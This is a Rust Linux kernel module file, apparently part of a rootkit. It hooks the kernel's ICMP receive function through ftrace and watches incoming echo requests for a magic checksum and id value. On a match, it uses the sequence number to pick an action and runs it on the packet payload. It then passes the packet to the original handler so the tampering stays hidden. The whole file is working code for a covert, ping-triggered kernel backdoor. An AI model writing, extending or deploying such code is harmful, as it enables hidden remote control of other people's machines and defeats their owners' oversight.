#![allow(dead_code)]

use core::ffi::{c_int, c_void};
use core::ptr;
use core::sync::atomic::{AtomicUsize, Ordering};

use kernel::c_str;
use kernel::prelude::*;

use crate::action::{self, ActionKind};
use crate::config;
use crate::hook::FtraceHook;
use crate::raw::{icmphdr, sk_buff};

static mut HOOK: FtraceHook = FtraceHook::new(c_str!("icmp_rcv"));
static ORIGINAL: AtomicUsize = AtomicUsize::new(0);
static CALLS: AtomicUsize = AtomicUsize::new(0);

pub fn install() -> Result<()> {
    unsafe {
        let hook = &mut *ptr::addr_of_mut!(HOOK);
        hook.install(hook_icmp_rcv as *const c_void)?;
        ORIGINAL.store(hook.address as usize, Ordering::Relaxed);
    }
    Ok(())
}

pub fn remove() {
    unsafe {
        (*ptr::addr_of_mut!(HOOK)).remove();
    }
    ORIGINAL.store(0, Ordering::Relaxed);
}

#[inline(never)]
unsafe extern "C" fn hook_icmp_rcv(skb: *mut sk_buff) -> c_int {
    unsafe {
        if !skb.is_null() && (*skb).data_len == 0 {
            let ptr = (*skb).data;
            let total = (*skb).len as usize;
            if !ptr.is_null() && total >= 10 {
                let icmph = ptr as *const icmphdr;
                let icmp_csum = u16::from_be((*icmph).checksum as u16);
                let icmp_id = u16::from_be((*icmph).un.echo.id as u16);
                let magic = ((icmp_csum as u32) << 16) | icmp_id as u32;

                if (*icmph).type_ == 8
                    && (*icmph).code == 0
                    && magic == config::TRIGGER_ICMP_MAGIC
                {
                    let seq = u16::from_be((*icmph).un.echo.sequence as u16);
                    if let Some(kind) = ActionKind::from_seq(seq) {
                        let data = core::slice::from_raw_parts(ptr.add(8), total - 10);
                        if action::dispatch(kind, data).is_err() {
                            pr_err!("action {:?} failed\n", kind);
                        }
                    }
                }
            }
        }
        let orig: unsafe extern "C" fn(*mut sk_buff) -> c_int =
            core::mem::transmute(ORIGINAL.load(Ordering::Relaxed));
        let ret = orig(skb);
        CALLS.fetch_add(1, Ordering::Relaxed);
        ret
    }
}
